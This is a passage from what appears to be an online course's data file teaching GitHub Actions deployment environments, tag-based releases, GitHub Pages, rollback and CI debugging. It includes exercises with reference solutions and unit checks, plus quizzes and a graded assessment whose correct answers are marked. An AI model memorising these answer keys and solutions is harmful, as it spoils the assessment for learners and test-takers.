          DEPLOY_TOKEN: \${{ secrets.DEPLOY_TOKEN }}

  smoke-test:
    needs: deploy-staging
    runs-on: ubuntu-latest
    steps:
      - run: curl --fail --silent --show-error --retry 5 --retry-delay 5 https://staging.example.com/healthz

  deploy-production:
    needs: [build, smoke-test]
    runs-on: ubuntu-latest
    environment:
      name: production
      url: https://app.example.com
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - uses: actions/checkout@v7
      - run: ./scripts/deploy.sh production "$DIGEST"
        env:
          DIGEST: \${{ needs.build.outputs.digest }}
          DEPLOY_TOKEN: \${{ secrets.DEPLOY_TOKEN }}
\`\`\`

(The build job here only fakes a digest so the example stays focused; in a real pipeline it is the image job from the previous lesson, and \`deploy.sh\` is your own script.) Both deploy jobs use the **same digest** from \`build\`. \`DEPLOY_TOKEN\` exists separately on each environment, so the staging job gets the staging token and the production job gets the production one.

## Protection rules

Configure these in Settings, Environments, for \`production\`:

- **Required reviewers**: up to six people or teams; one approval releases the job. You can also prevent people from approving their own deployments.
- **Wait timer**: a delay after the job is triggered before it may proceed, giving time to spot a problem in staging.
- **Deployment branches and tags**: only allow, for example, \`main\` and \`v*\` tags to deploy here, so a workflow on a feature branch cannot use production secrets.

When \`deploy-production\` is reached, the run pauses with "Waiting for review". Reviewers see the run, the commit and the staging result, then approve or reject. Only after approval does the job start and receive production secrets. Every deployment is recorded with its environment URL in the repository's deployment history. Note that availability of some protection rules for private repositories depends on your GitHub plan; check the environments documentation.

## Designing the gates

Choose reviewers who can judge a release, such as the on-call engineer or a product owner, and use a team rather than one person so approvals do not wait for holidays. Tell reviewers what to check: the staging URL works, the smoke test passed, the change log makes sense, and the digest matches the release. Allowing \`v*\` tags as well as \`main\` in the deployment rule lets tagged releases deploy while feature branches cannot. Organisations can also add custom deployment protection rules provided by GitHub Apps, for example to block deploys while an incident is open.

## Misconception: "an approval step is just a slower deploy"

The approval moves a decision to the right person at the right time, with evidence in front of them: green tests, a staging URL and the exact digest. Combined with branch restrictions and environment secrets, it also turns "anyone who can edit a workflow can deploy" into "only reviewed code, approved by a named person, can deploy".

## Try it: a smoke test that fails properly

\`curl --fail\` makes HTTP errors non-zero exit codes, which is what a CI step needs:

\`\`\`bash
curl --fail --silent --show-error http://127.0.0.1:9/healthz >/dev/null 2>&1; echo "exit code: $?"
# Output:
# exit code: 7
\`\`\`

Nothing listens on port 9 locally, so curl exits with code 7 (could not connect) and the step would fail, stopping the production deploy.`,
          keyTerms: [
            { term: "Required reviewers", definition: "Environment protection rule that pauses a job until a listed person or team approves." },
            { term: "Wait timer", definition: "Environment rule that delays a job for a set time after it is triggered." },
            { term: "Deployment branch rule", definition: "Environment rule restricting which branches or tags may deploy to it." },
          ],
          exercise: {
            type: "order",
            title: "Order a staged release",
            prompt: "Put the events of one change's journey through the pipeline above in order.",
            items: [
              "The pull request passes required checks and is merged to main",
              "The build job produces an image and records its digest",
              "deploy-staging releases that digest to staging using staging secrets",
              "The smoke test checks the staging health endpoint",
              "The run pauses at deploy-production waiting for review",
              "A reviewer approves and production secrets are released to the job",
              "deploy-production releases the same digest to production",
            ],
            explain: "One artifact flows through every stage. Secrets for an environment are only released when the job that uses it starts, which for production is after approval.",
          },
          check: [
            {
              type: "scenario",
              scenario: "A developer edits a workflow on a feature branch to add a job with `environment: production` that prints the deploy token's length. Production has required reviewers and allows deployments only from `main`.",
              prompt: "What happens when the workflow runs on the feature branch?",
              options: [
                "The job runs immediately because it only prints the length",
                "It is rejected by the deployment branch rule",
                "The job runs after any repository member approves it",
                "The job receives the token but masking hides it from the log",
              ],
              answer: 1,
              feedback: [
                "Protection rules apply whatever the job does.",
                "Correct. The deployment branch rule refuses jobs from branches other than main.",
                "The branch rule blocks it before any approval, and only the listed reviewers could approve anyway.",
                "The token is never released to the job, so masking is not involved.",
              ],
              explain: "Deployment branch rules and environment secrets stop unreviewed workflows from touching production.",
            },
            {
              type: "single",
              prompt: "Why does the example put DEPLOY_TOKEN on each environment rather than on the repository?",
              options: [
                "Repository secrets cannot be passed through env to a script",
                "Each job gets only its own environment's token",
                "Environment secrets are encrypted, while repository secrets are not",
                "GitHub limits repositories to a single secret value per name",
              ],
              answer: 1,
              feedback: [
                "Repository secrets work through env as well; the issue is who can read them.",
                "Correct. Scoping by environment limits exposure and ties production credentials to approval.",
                "Both are encrypted.",
                "Each name is unique per level, but that is not the reason for the design.",
              ],
              explain: "Environment secrets limit each credential to the gated jobs that need it.",
            },
          ],
          takeaways: [
            "Promote one artifact through staging and production jobs, each bound to an environment.",
            "Required reviewers, wait timers and deployment branch rules gate production and its secrets.",
            "Smoke tests must exit non-zero on failure so they actually stop the release.",
          ],
          resources: [
            { title: "GitHub Docs: Managing environments for deployment", url: "https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments", note: "Protection rules and environment secrets" },
          ],
        },
        {
          id: "releases-pages-and-rollback",
          title: "Release automation, GitHub Pages and rollback",
          objectives: [
            "Automate GitHub releases from semantic version tags",
            "Deploy a static site to GitHub Pages with a workflow",
            "Plan a rollback that does not depend on rebuilding old code",
          ],
          body: `A release is a promise to users: this version, with these changes, is ready. Automating it removes the error-prone manual steps; planning rollback makes the promise safe to keep.

## Releases from tags

Semantic versioning (\`MAJOR.MINOR.PATCH\`) tells users what to expect: a major bump may break them, a minor adds features, a patch fixes bugs. A hyphenated suffix such as \`2.0.0-rc.1\` marks a **pre-release**. Pushing a tag can trigger the release:

\`\`\`yaml
name: Release
on:
  push:
    tags: ["v*.*.*"]

permissions:
  contents: read

jobs:
  release:
    runs-on: ubuntu-latest
    permissions:
      contents: write
    steps:
      - uses: actions/checkout@v7
      - name: Create GitHub release
        shell: bash
        env:
          GH_TOKEN: \${{ github.token }}
          TAG: \${{ github.ref_name }}
        run: |
          if [[ "$TAG" == *-* ]]; then
            gh release create "$TAG" --verify-tag --generate-notes --prerelease
          else
            gh release create "$TAG" --verify-tag --generate-notes
          fi
\`\`\`

The GitHub CLI is preinstalled on GitHub-hosted runners and reads \`GH_TOKEN\`. \`--generate-notes\` writes release notes from the merged pull requests since the previous release, so good PR titles become good release notes. Many teams also keep a human-written \`CHANGELOG.md\` in the Keep a Changelog format and paste its section in. Note the tag name arrives through \`env\`, not \`\${{ }}\` in the script: tag names are text someone chose.

### Choosing the next version

Someone still has to decide whether the next release is a major, minor or patch bump. Many teams make that mechanical with **Conventional Commits**: a \`fix:\` commit implies a patch, a \`feat:\` commit a minor release, and a \`!\` after the type or a \`BREAKING CHANGE:\` footer a major one. Tools can then compute the version and draft the notes, but a human should still read the notes before tagging, because commit messages describe intent, not impact.

## Deploying to GitHub Pages

Set the repository's Pages source to **GitHub Actions**, then:

\`\`\`yaml
name: Deploy site
on:
  push:
    branches: [main]
  workflow_dispatch:

permissions:
  contents: read

concurrency:
  group: pages
  cancel-in-progress: false

jobs:
  build:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      pages: read
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: 22
          cache: npm
      - run: npm ci && npm run build
      - uses: actions/configure-pages@v6
      - uses: actions/upload-pages-artifact@v5
        with:
          path: dist

  deploy:
    needs: build
    runs-on: ubuntu-latest
    permissions:
      pages: write
      id-token: write
    environment:
      name: github-pages
      url: \${{ steps.deployment.outputs.page_url }}
    steps:
      - id: deployment
        uses: actions/deploy-pages@v5
\`\`\`

Unlike publishing straight from a branch, this lets you build first, so the site is generated by a tested build. \`configure-pages\` reads the site's settings, so the build job needs \`pages: read\` as well as \`contents: read\`; without it the step fails. The deploy job needs \`pages: write\` and \`id-token: write\` and runs in the \`github-pages\` environment, where you can add protection rules.

## Rollback

Something will eventually go wrong in production. Decide now how to undo it:

- **Redeploy the previous artifact.** Because you deploy by digest or version, rolling back is deploying the last known-good one. Keep a record of what was deployed when. GitHub's deployment history shows the commit, status and logs, not the image digest, so have the deploy job write the digest to its summary or to a deployment record. Keep old artifacts long enough too: artifacts expire after their retention period, while registry images stay until you delete them.
- **Revert the commit** and let the normal pipeline ship the revert. Slower, but fully tested and recorded.
- **Roll forward** with a fix when the problem is small and well understood.

A small manual workflow makes the first option quick and repeatable:

\`\`\`yaml
# .github/workflows/rollback.yml
name: Roll back production
on:
  workflow_dispatch:
    inputs:
      digest:
        description: "Known-good image digest, from the deployment record"
        type: string
        required: true

permissions:
  contents: read

jobs:
  rollback:
    runs-on: ubuntu-latest
    environment:
      name: production
      url: https://app.example.com
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - uses: actions/checkout@v7
      - name: Redeploy the digest
        shell: bash
        env:
          DIGEST: \${{ inputs.digest }}
          DEPLOY_TOKEN: \${{ secrets.DEPLOY_TOKEN }}
        run: |
          if [[ ! "$DIGEST" =~ ^sha256:[0-9a-f]{64}$ ]]; then
            echo "::error::Expected sha256: followed by 64 hex characters"
            exit 1
          fi
          ./scripts/deploy.sh production "$DIGEST"
          echo "Rolled back to $DIGEST" >> "$GITHUB_STEP_SUMMARY"
\`\`\`

The "Run workflow" button appears once the file is on the default branch. Run it from \`main\`. Nothing is rebuilt, the job still waits for the production reviewers, and the environment's deployment branch rule refuses a run started from any other branch. The digest is typed by a person, so it arrives through \`env\` and is checked before use.

Database changes complicate all three: an old version may not work with a new schema. Make schema changes backward compatible (add first, remove later) so the previous version can still run.

## Misconception: "rollback means checking out the old tag and rebuilding"

Rebuilding old code today can pull different dependencies or base images, the same trap as rebuilding per environment. Roll back to the artifact you already tested.

## Try it: classify version tags

\`\`\`python
for tag in ["v1.4.2", "v2.0.0-rc.1", "1.4.2", "v1.4"]:
    stable = tag.startswith("v") and tag.count(".") == 2 and "-" not in tag
    print(tag, "stable" if stable else "not a stable vX.Y.Z tag")
# Output:
# v1.4.2 stable
# v2.0.0-rc.1 not a stable vX.Y.Z tag
# 1.4.2 not a stable vX.Y.Z tag
# v1.4 not a stable vX.Y.Z tag
\`\`\`

The exercise makes this check strict enough to trust in a pipeline.`,
          keyTerms: [
            { term: "Semantic versioning", definition: "MAJOR.MINOR.PATCH numbering where each part signals the kind of change." },
            { term: "Pre-release", definition: "A version with a hyphenated suffix, such as 2.0.0-rc.1, that ranks before the plain version." },
            { term: "Rollback", definition: "Returning production to a previous known-good version, ideally by redeploying its artifact." },
          ],
          exercise: {
            type: "code",
            language: "python",
            title: "Release channel from a tag",
            prompt: "Write `release_channel(tag)` returning `\"stable\"`, `\"prerelease\"` or `\"invalid\"`.\n\nA valid tag is `v` followed by `MAJOR.MINOR.PATCH`, optionally followed by `-` and a pre-release part. MAJOR, MINOR and PATCH must be non-empty strings of the digits 0 to 9 with no leading zero (except `0` itself). The pre-release part must be non-empty, contain only ASCII letters, digits, `-` and `.`, and have no empty dot-separated pieces. A piece made only of digits must not have a leading zero either (except `0` itself). Build metadata, such as `+build.5`, is not allowed. Return `\"prerelease\"` when that part is present, `\"stable\"` otherwise.",
            starter: "def release_channel(tag):\n    return \"stable\"\n",
            solution: "ALLOWED = \"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-\"\n\n\ndef is_number(part):\n    return part.isascii() and part.isdigit() and (part == \"0\" or not part.startswith(\"0\"))\n\n\ndef is_prerelease_piece(piece):\n    if not piece or any(ch not in ALLOWED for ch in piece):\n        return False\n    return is_number(piece) if piece.isdigit() else True\n\n\ndef release_channel(tag):\n    if not tag.startswith(\"v\"):\n        return \"invalid\"\n    core, sep, pre = tag[1:].partition(\"-\")\n    parts = core.split(\".\")\n    if len(parts) != 3 or not all(is_number(p) for p in parts):\n        return \"invalid\"\n    if not sep:\n        return \"stable\"\n    if not all(is_prerelease_piece(p) for p in pre.split(\".\")):\n        return \"invalid\"\n    return \"prerelease\"\n",
            tests: [
              { name: "stable", check: "release_channel('v1.4.2') == 'stable' and release_channel('v0.0.0') == 'stable'" },
              { name: "pre-releases", check: "release_channel('v2.0.0-rc.1') == 'prerelease' and release_channel('v1.0.0-beta-2') == 'prerelease'" },
              { name: "missing v or parts", check: "release_channel('1.4.2') == 'invalid' and release_channel('v1.4') == 'invalid'" },
              { name: "leading zeros rejected", check: "release_channel('v01.2.3') == 'invalid' and release_channel('v1.02.3') == 'invalid' and release_channel('v1.2.03') == 'invalid'" },
              { name: "every part must be a number", check: "release_channel('v1.x.3') == 'invalid' and release_channel('v1.2.x') == 'invalid' and release_channel('v1.\u0662.3') == 'invalid'" },
              { name: "bad pre-release parts", check: "release_channel('v1.2.3-') == 'invalid' and release_channel('v1.2.3-rc..1') == 'invalid' and release_channel('v1.2.3-rc_1') == 'invalid' and release_channel('v1.2.3-rc+1') == 'invalid' and release_channel('v1.2.3-a/b') == 'invalid'" },
              { name: "numeric pre-release pieces", check: "release_channel('v1.2.3-01') == 'invalid' and release_channel('v1.2.3-rc.01') == 'invalid' and release_channel('v1.2.3-0') == 'prerelease' and release_channel('v1.2.3-01a') == 'prerelease'" },
            ],
            hints: ["str.partition('-') splits off the pre-release at the first hyphen.", "Check the three numeric parts before looking at the pre-release.", "Python's str.isdigit() also accepts digits from other scripts; combine it with str.isascii()."],
          },
          check: [
            {
              type: "scenario",
              scenario: "Version 3.2.0 is deployed and errors spike. 3.1.4 ran fine for a month. Its image is still in GHCR, recorded by digest in the deployment record.",
              prompt: "What is the safest immediate rollback?",
              options: [
                "Check out the v3.1.4 tag, rebuild the image and deploy the new build",
                "Redeploy the recorded 3.1.4 digest through the production environment",
                "Delete the 3.2.0 image from GHCR so servers fall back automatically",
                "Edit the running containers by hand to remove the new feature",
              ],
              answer: 1,
              feedback: [
                "A rebuild can differ from what ran for a month; you would be deploying untested bytes.",
                "Correct. The exact artifact that ran fine is redeployed, with the usual approvals and records.",
                "Deleting an image does not change what is running, and breaks the audit trail.",
                "Manual edits are unrecorded, unrepeatable and easy to get wrong under pressure.",
              ],
              explain: "Roll back to the known-good artifact by digest; then fix forward or revert through the pipeline.",
            },
            {
              type: "multi",
              prompt: "A Pages deploy job uses `actions/deploy-pages`. Which permissions must the deploy job have? Select all that apply.",
              options: [
                "pages: write",
                "id-token: write",
                "contents: write",
                "packages: write",
              ],
              answers: [0, 1],
              feedback: [
                "Correct. It lets the job create the Pages deployment.",
                "Correct. deploy-pages uses an OIDC token to verify the deployment's source.",
                "The deploy job does not push commits. Reading the code is the build job's task, and contents: read is enough for that.",
                "Packages are for registries such as GHCR, not Pages.",
              ],
              explain: "The Pages deploy job needs pages: write and id-token: write, in the github-pages environment.",
            },
          ],
          takeaways: [
            "Trigger releases from semver tags, mark hyphenated versions as pre-releases, and pass tag names via env.",
            "Deploy Pages with build, upload-pages-artifact and deploy-pages, with pages: read for the build job, and pages: write and id-token: write for the deploy job.",
            "Roll back by redeploying a recorded known-good artifact; keep schema changes backward compatible.",
          ],
          resources: [
            { title: "GitHub Docs: Using custom workflows with GitHub Pages", url: "https://docs.github.com/en/pages/getting-started-with-github-pages/using-custom-workflows-with-github-pages", note: "configure-pages, upload-pages-artifact, deploy-pages" },
            { title: "Keep a Changelog", url: "https://keepachangelog.com/en/1.1.0/", note: "A widely used changelog format" },
            { title: "Conventional Commits", url: "https://www.conventionalcommits.org/en/v1.0.0/", note: "Commit message convention that maps to semver bumps" },
          ],
        },
        {
          id: "debugging-failed-runs",
          title: "Debugging failed, flaky and slow runs",
          objectives: [
            "Diagnose a failed run from its logs, annotations and debug logging",
            "Reproduce CI failures locally and explain common works-on-my-machine causes",
            "Identify flaky tests, cache misses and wasted minutes",
          ],
          body: `Pipelines fail. A good engineer turns "CI is red again" into a diagnosis in minutes, with a method rather than guesswork.

## A method for any red run

1. **Find the first error, not the last.** Open the failed job, expand the failed step and scroll to the earliest error. Later errors are often consequences. Errors written as annotations (\`::error file=src/app.js,line=12::message\`) also appear on the run summary and next to the code in the pull request.
2. **Ask what changed.** Compare with the last green run: the commit, the dependency lockfile, the runner image version (printed in the "Set up job" step), the action versions.
3. **Turn up the logging if needed.** Re-run the job with **Enable debug logging** ticked, or set a repository secret or variable \`ACTIONS_STEP_DEBUG\` to \`true\` for step debug logs, and \`ACTIONS_RUNNER_DEBUG\` to \`true\` for runner diagnostic logs (included in the downloadable log archive).
4. **Re-run deliberately.** "Re-run failed jobs" repeats only the failures, with the same commit and inputs. If a re-run passes with no change, you have a flaky test or an external dependency, not a fix.
5. **Reproduce locally** with the same commands and versions: the same \`npm ci && npm test\`, the same Node version, ideally in a container from the same base image. Community tools such as \`act\` can emulate some workflows, but differences from real runners are common, so treat them as a convenience.

## Works on my machine: the usual suspects

| Symptom in CI | Likely cause |
|---|---|
| File not found that exists locally | No checkout step, or case mismatch: Linux file systems are case-sensitive, macOS and Windows usually are not |
| Date or time tests fail | Runners use UTC; your laptop does not |
| Different behaviour than locally | Unpinned runtime or dependencies; a global tool installed only on your machine |
| Secret is empty | Fork PR, Dependabot PR, or environment secret without the environment |
| A workflow never started | YAML error, filters excluded it, the pull request has a merge conflict, an Actions event policy blocks the event (public repositories block pull_request_target by default), or it was triggered by an event created with the GITHUB_TOKEN, which generally does not start new workflow runs. Exceptions: workflow_dispatch and repository_dispatch start normally, and a pull request that the token opens, updates or reopens creates runs that wait for someone with write access to approve them |
| Job killed after hours | Default job timeout is 360 minutes; set \`timeout-minutes\` lower so hangs fail fast |

## Flaky tests and cache misses

A **flaky test** passes and fails on the same commit. Automatic retries hide it and teach everyone to ignore red. Instead, find it (look for tests that both passed and failed on one SHA), quarantine it in a separate non-blocking job with an owner and an issue, and fix the cause: shared state, ordering, real network calls, time or randomness.

**Cache misses** show up as slow runs with "Cache not found". Check the key: if it contains something that changes with every commit or run, such as \`github.sha\` or a timestamp, new runs will almost always miss. Check scope: a feature branch cannot use another feature branch's cache.

## Minutes cost money

Public repositories get standard GitHub-hosted runners free. Private repositories use a monthly allowance, and macOS and Windows runners consume minutes faster than Linux ones; see GitHub's billing docs for current rates. Cheap wins: cancel superseded runs with concurrency, set \`timeout-minutes\`, cache dependencies, trim the matrix on pull requests, and shorten artifact retention.

## Misconception: "if a re-run passes, the problem is solved"

A pass after a re-run proves only that the failure is intermittent. Intermittent failures get worse as test suites grow, and each one costs someone a context switch. Log it and fix it.

## Try it: the classic UTC failure

\`\`\`python
import datetime
ts = 1767225600
print(datetime.datetime.fromtimestamp(ts, datetime.timezone.utc).date())
print(datetime.datetime.fromtimestamp(ts, datetime.timezone(datetime.timedelta(hours=-5))).date())
# Output:
# 2026-01-01
# 2025-12-31
\`\`\`

The same instant is a different calendar date five hours west of UTC. A test that formats "today" without an explicit time zone passes on a laptop in New York and fails on a UTC runner. Make time zones explicit in code and tests.`,
          keyTerms: [
            { term: "Flaky test", definition: "A test that both passes and fails on the same code without changes." },
            { term: "ACTIONS_STEP_DEBUG", definition: "Secret or variable that, when true, adds step debug logs to runs." },
            { term: "timeout-minutes", definition: "Job or step setting that fails it after a time limit; jobs default to 360 minutes." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Find flaky tests",
            prompt: "Write `flakyTests(results)`. Each result is `{ sha, test, outcome }` where outcome is `\"pass\"` or `\"fail\"`. A test is flaky if, for at least one SHA, it has both a pass and a fail. Return the flaky test names sorted alphabetically, without duplicates.",
            starter: "function flakyTests(results) {\n  return [];\n}",
            solution: "function flakyTests(results) {\n  const seen = {};\n  for (const r of results) {\n    const key = r.test + \"@\" + r.sha;\n    if (!seen[key]) seen[key] = { test: r.test, pass: false, fail: false };\n    seen[key][r.outcome] = true;\n  }\n  const flaky = new Set();\n  for (const k of Object.keys(seen)) if (seen[k].pass && seen[k].fail) flaky.add(seen[k].test);\n  return [...flaky].sort();\n}",
            tests: [
              { name: "pass and fail on one SHA is flaky", check: "JSON.stringify(flakyTests([{sha:'a1',test:'login',outcome:'pass'},{sha:'a1',test:'login',outcome:'fail'}])) === JSON.stringify(['login'])" },
              { name: "fail on a new SHA is a regression, not flakiness", check: "flakyTests([{sha:'a1',test:'cart',outcome:'pass'},{sha:'b2',test:'cart',outcome:'fail'}]).length === 0" },
              { name: "sorted and unique", check: "JSON.stringify(flakyTests([{sha:'a',test:'z',outcome:'fail'},{sha:'a',test:'z',outcome:'pass'},{sha:'b',test:'z',outcome:'fail'},{sha:'b',test:'z',outcome:'pass'},{sha:'a',test:'m',outcome:'pass'},{sha:'a',test:'m',outcome:'fail'}])) === JSON.stringify(['m','z'])" },
              { name: "results for one test need not be next to each other", check: "JSON.stringify(flakyTests([{sha:'a',test:'x',outcome:'pass'},{sha:'a',test:'y',outcome:'pass'},{sha:'a',test:'x',outcome:'fail'}])) === JSON.stringify(['x'])" },
              { name: "always failing is not flaky", check: "flakyTests([{sha:'a',test:'x',outcome:'fail'},{sha:'a',test:'x',outcome:'fail'}]).length === 0" },
            ],
            hints: ["Group by test and SHA together.", "Use a Set for the names, then sort."],
          },
          check: [
            {
              type: "scenario",
              scenario: "Tests pass on every developer's Mac but fail in CI with `Cannot find module './Utils/format'`. The file in the repository is `src/utils/format.js`.",
              prompt: "What is the most likely cause?",
              options: [
                "The runner's Node.js version does not support relative imports",
                "Linux file systems are case-sensitive, so Utils and utils differ there",
                "npm ci skipped installing local files that are not in the lockfile",
                "The checkout step only fetches files that changed in the last commit",
              ],
              answer: 1,
              feedback: [
                "Relative imports work in every supported Node.js version.",
                "Correct. macOS usually ignores case; Linux runners do not, so fix the import's casing.",
                "npm ci installs packages; your source files come from checkout.",
                "Checkout fetches the full working tree for the commit, not only changed files.",
              ],
              explain: "Case-sensitivity differences between macOS and Linux are a common works-on-my-machine failure.",
            },
            {
              type: "single",
              prompt: "A cache step reports a miss on every run. Its key is `deps-${{ runner.os }}-${{ github.sha }}`. Why?",
              options: [
                "runner.os is not available when the cache step runs",
                "The key includes the commit SHA, which changes with every commit",
                "Caches are always disabled for workflows triggered by push",
                "hashFiles must appear in every cache key or saving fails",
              ],
              answer: 1,
              feedback: [
                "runner.os is available throughout the job.",
                "Correct. Key the cache on the lockfile hash, which only changes when dependencies change.",
                "Push-triggered workflows can save and restore caches.",
                "hashFiles is the usual choice, not a requirement; the problem is the volatile SHA.",
              ],
              explain: "A key containing a per-commit value misses on every new commit; use content hashes of dependency files.",
            },
          ],
          takeaways: [
            "Start from the first error, compare with the last green run, then add debug logging if needed.",
            "Reproduce with the same commands and versions; watch for case sensitivity, UTC and unpinned tools.",
            "Quarantine and fix flaky tests instead of retrying, and cut wasted minutes with timeouts and concurrency.",
          ],
          resources: [
            { title: "GitHub Docs: Enabling debug logging", url: "https://docs.github.com/en/actions/how-tos/monitor-workflows/enable-debug-logging", note: "ACTIONS_STEP_DEBUG and ACTIONS_RUNNER_DEBUG" },
            { title: "GitHub Docs: Workflow commands", url: "https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-commands", note: "Annotations, groups, masking and summaries" },
          ],
        },
      ],
      assessment: {
        passMark: 0.7,
        questions: [
          {
            type: "debug",
            prompt: "This job should push images only from main and tags, never from pull requests. Click the line that breaks that rule.",
            language: "text",
            code: "- id: build\n  uses: docker/build-push-action@v7\n  with:\n    context: .\n    push: true\n    tags: ${{ steps.meta.outputs.tags }}",
            answerLine: 5,
            fix: "    push: ${{ github.event_name != 'pull_request' }}",
            explain: "push: true pushes on every event, including pull requests. Make it conditional on the event.",
          },
          {
            type: "scenario",
            scenario: "Your team wants production deployments to need a named approver, to happen only from main, and to use credentials no other job can read.",
            prompt: "Which combination achieves all three?",
            options: [
              "A workflow_dispatch trigger that only admins can use, plus a repository-level secret",
              "An environment with required reviewers, a main-only rule and its own secrets",
              "A CODEOWNERS entry for the workflow file plus an organisation secret shared with it",
              "A concurrency group named production and a configuration variable holding the token",
            ],
            answer: 1,
            feedback: [
              "A manual trigger can be started by anyone with write access, and repository secrets are readable by every job.",
              "Correct. Each requirement maps to one environment feature.",
              "CODEOWNERS governs review of file changes, not deployments, and organisation secrets are broad.",
              "Concurrency serialises deployments but approves nothing, and variables are not secret.",
            ],
            explain: "Environments bundle approval, branch restrictions and scoped secrets.",
          },
          {
            type: "fill",
            prompt: "To get step debug logs on future runs, set a repository secret or variable named `____` to `true`.",
            accept: ["ACTIONS_STEP_DEBUG"],
            explain: "ACTIONS_STEP_DEBUG enables step debug logging; ACTIONS_RUNNER_DEBUG enables runner diagnostic logs.",
          },
          {
            type: "single",
            prompt: "A release workflow creates a tag with `git push` using the GITHUB_TOKEN. A second workflow with `on: push: tags` never starts. Why?",
            options: [
              "Tags pushed from runners are rejected by GitHub's push protection rules",
              "GITHUB_TOKEN events generally don't start new workflow runs",
              "It needs `contents: write` to be triggered",
              "Tag triggers only fire for tags created through the GitHub web interface",
            ],
            answer: 1,
            feedback: [
              "The push succeeds; it just does not trigger workflows.",
              "Correct. This prevents accidental recursive runs. The exceptions are workflow_dispatch, repository_dispatch and some pull_request events, which wait for approval; a tag push is not one.",
              "Permissions affect what a running job can do, not whether a workflow is triggered.",
              "Tag pushes from the command line trigger workflows normally when made with a user's credentials.",
            ],
            explain: "GITHUB_TOKEN-created events do not trigger new runs, apart from documented exceptions. Chain with workflow_call or workflow_dispatch instead.",
          },
          {
            type: "multi",
            prompt: "Which actions reduce wasted Actions minutes without reducing test quality on main? Select all that apply.",
            options: [
              "Cancel superseded PR runs with a concurrency group",
              "Set timeout-minutes so hung jobs fail early",
              "Retry every failed job three times automatically",
              "Cache dependency downloads keyed on the lockfile",
              "Skip the integration tests whenever a run is taking too long",
            ],
            answers: [0, 1, 3],
            feedback: [
              "Correct. Runs for outdated commits add nothing.",
              "Correct. A hang otherwise burns up to the default 360 minutes.",
              "Retries multiply minutes and hide flaky tests.",
              "Correct. Fewer downloads, same verification by npm ci or pip.",
              "This saves minutes by dropping coverage, so a slow run on main could pass without being tested.",
            ],
            explain: "Cancel, cap and cache; do not hide failures with retries.",
          },
          {
            type: "short",
            prompt: "A test fails in CI about once in ten runs, and re-running fixes it. Describe how you would handle it.",
            modelAnswer: "Confirm it is flaky by finding passes and failures on the same commit. Quarantine it in a non-blocking job with an owner and an issue so it stops blocking merges without being forgotten. Then find the cause, typically shared state, test order, timing, time zones, randomness or real network calls, fix it, and move it back into the required suite. Avoid blanket automatic retries.",
            keyPoints: ["Confirm flakiness on the same commit", "Quarantine with an owner rather than ignoring or retrying", "Find and fix the root cause, then restore it"],
          },
        ],
      },
    },
  ],
  project: {
    title: "Ship it safely: a complete CI/CD pipeline for a small web service",
    brief: `You are the first DevOps-minded engineer on a small team that maintains **todo-api**, a tiny Node.js or Python web service with a health endpoint and a handful of tests. Today, someone runs the tests by hand, builds a container image on their laptop and copies it to a server. Releases are stressful and nobody can say exactly which code is running.

Build the pipeline that replaces all of that, in a **public practice repository you own** (for example \`your-name/todo-api-pipeline\`). Use your own small app or write one with three endpoints and at least six tests. Everything must use safe placeholders: \`example.com\` hosts, \`example-not-a-real-token\` style values, and a deploy script that **simulates** deployment (for example, it prints the target and digest and writes a deployment record file) rather than touching real infrastructure. GitHub Pages and GHCR in your own account are fine.

Your pipeline must cover:

- **Pull request CI**: lint, unit tests across a matrix of two runtime versions, a coverage report uploaded as an artifact, and a single required "CI passed" job that branch protection can rely on.
- **Security hardening**: least-privilege \`permissions\` in every workflow, third-party actions fixed to exact commits (a committed \`.github/workflows/actions.lock\`, or full commit SHAs with version comments), Dependabot for your package ecosystem and for GitHub Actions, and no untrusted context values interpolated into \`run\` scripts.
- **Container delivery**: build the image on every PR without pushing; on version tags, push to \`ghcr.io/<you>/todo-api\` with semver and SHA tags, and record the digest.
- **Staged deployment**: deploy the recorded digest to a \`staging\` environment, run a smoke test, then pause for approval on a \`production\` environment with a required reviewer and a deployment branch or tag rule. Nothing real is deployed, so for the smoke test start the image by digest on the runner with \`docker run\` and call its health endpoint on \`localhost\`. If the GHCR package is private, that job must log in to GHCR and needs \`packages: read\`.
- **Releases**: create a GitHub release with generated notes on each \`vX.Y.Z\` tag, marked as a pre-release for hyphenated versions.
- **Runbook**: a \`docs/RUNBOOK.md\` that explains how to deploy, roll back to a previous digest, re-run with debug logging, handle a flaky test and respond to a leaked secret.

The result should be something you can show in a job interview: a repository where every claim in the README can be checked by opening the Actions tab.`,
    requirements: [
      "Every pull request to main runs lint and tests on at least two runtime versions via a matrix, installs dependencies from a committed lockfile with a reproducible command, and uploads a coverage report artifact with a unique name per matrix job",
      "A summary job named `ci-passed` needs all CI jobs, runs with `if: always()`, fails unless every needed job succeeded, and is the only required status check on main, enforced by a branch ruleset or protection rule",
      "Every workflow declares `permissions`, starting from `contents: read`, with write scopes granted only to the jobs that need them",
      "All third-party actions are fixed to exact commits, either by a committed `.github/workflows/actions.lock` that covers every workflow or by full 40-character commit SHAs with a version comment, and `.github/dependabot.yml` covers both the app's package ecosystem and `github-actions`",
      "No `run` script contains `${{ }}` expressions from untrusted contexts (titles, bodies, branch names, commit messages); such values are passed through `env`",
      "The image builds on pull requests without pushing, and on `v*.*.*` tags is pushed to GHCR with version and SHA tags; the image digest is written to the job summary and passed to later jobs as an output",
      "Deployment uses `staging` and `production` environments; production has a required reviewer and only accepts deployments from main or version tags; both deploy the same digest",
      "Tag pushes create a GitHub release with generated notes, marked as a pre-release when the version has a hyphenated suffix",
      "docs/RUNBOOK.md documents deploy, rollback by digest, debug logging, flaky-test handling and leaked-secret response",
    ],
    milestones: [
      {
        id: "pr-ci",
        title: "Pull request CI",
        description: "Create the app (or adopt your own), add lint and tests, and write ci.yml with a matrix, cached reproducible installs, coverage artifacts and the ci-passed summary job.",
        checks: [
          "Opening a PR shows one check per matrix combination plus ci-passed",
          "Breaking a test turns the PR red and ci-passed fails (it uses if: always(), so it is never merely skipped), blocking the merge",
          "Each matrix job's coverage artifact downloads from the run summary",
          "A second run shows a cache restore for dependencies",
        ],
      },
      {
        id: "hardening",
        title: "Security hardening",
